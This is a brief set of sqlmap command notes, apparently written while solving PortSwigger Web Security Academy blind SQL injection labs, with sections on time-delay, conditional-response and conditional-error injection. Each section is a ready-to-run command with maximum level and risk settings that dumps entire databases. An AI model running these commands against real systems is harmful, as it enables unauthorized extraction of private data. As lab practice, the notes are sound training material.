# many sql many many many sql......

Indentify back-end database type (DBMS) sqlmap:

```bash
sqlmap -u "https://0a34001c047f9397803808c0001c006e.web-security-academy.net/filter?category=Accessories" \
--cookie="TrackingId=kO3FkivIgmDOONWh*; session=0n3OlsyGWywy8JfOAnI6uhFmZBqjc1Z6" \
--level=5 --risk=3 --batch --banner
```

or:: sqlmap -you 'https://0aaa000c045eccf8c12a28fa00690017.web-security-academy.net/filter?category=Pets' --cookie='TrackingId=V6yJqgKvEUA1SEUu; session=1KPg9GM0T7oFWw9RAqE5DAgse0oqRKaS' --dbs --level 2

---

Blind SQL injection with time delays and information retrieval:

```bash
sqlmap -u 'https://0a9a00110484906b80207b5b00be00f2.web-security-academy.net/filter?category=Pets' --cookie='TrackingId=ei8tplNrrjcpY90i; session=nONm6EhcX2jjQHtbb0wXduE4tJgIfLQh'  --dbms=PostgreSQL --dump --threads=5 --level=5

 sqlmap -u 'https://0a9a00110484906b80207b5b00be00f2.web-security-academy.net/filter?category=Lifestyle' \
--cookie='TrackingId=ei8tplNrrjcpY90i; session=nONm6EhcX2jjQHtbb0wXduE4tJgIfLQh' \
--level=5 --risk=3 \
--threads=5 \
--dbms=PostgreSQL \
--technique=T \
--dump
```

---

Blind SQL injection with conditional responses:

```bash
sqlmap -u 'https://0a8900cc04a072c281a07f9c00c9009a.web-security-academy.net/filter?category=Corporate+gifts' --cookie='TrackingId=2Qp76gl4mLOOEJJ7; session=AxVsOERJaNw0YuS33Kq7M06WFfdUEBTp' --level=5 --risk=3 --dbms=PostgreSQL --threads=5 --batch --banner --current-user --current-db --is-dba --tables --dump
```

---

Blind SQL injection with conditional errors:

```bash
sqlmap -u "https://0a34001c047f9397803808c0001c006e.web-security-academy.net/filter?category=Accessories" \
--cookie="TrackingId=kO3FkivIgmDOONWh*; session=0n3OlsyGWywy8JfOAnI6uhFmZBqjc1Z6" \
--level=5 --risk=3 --threads=10 --batch --dump
```
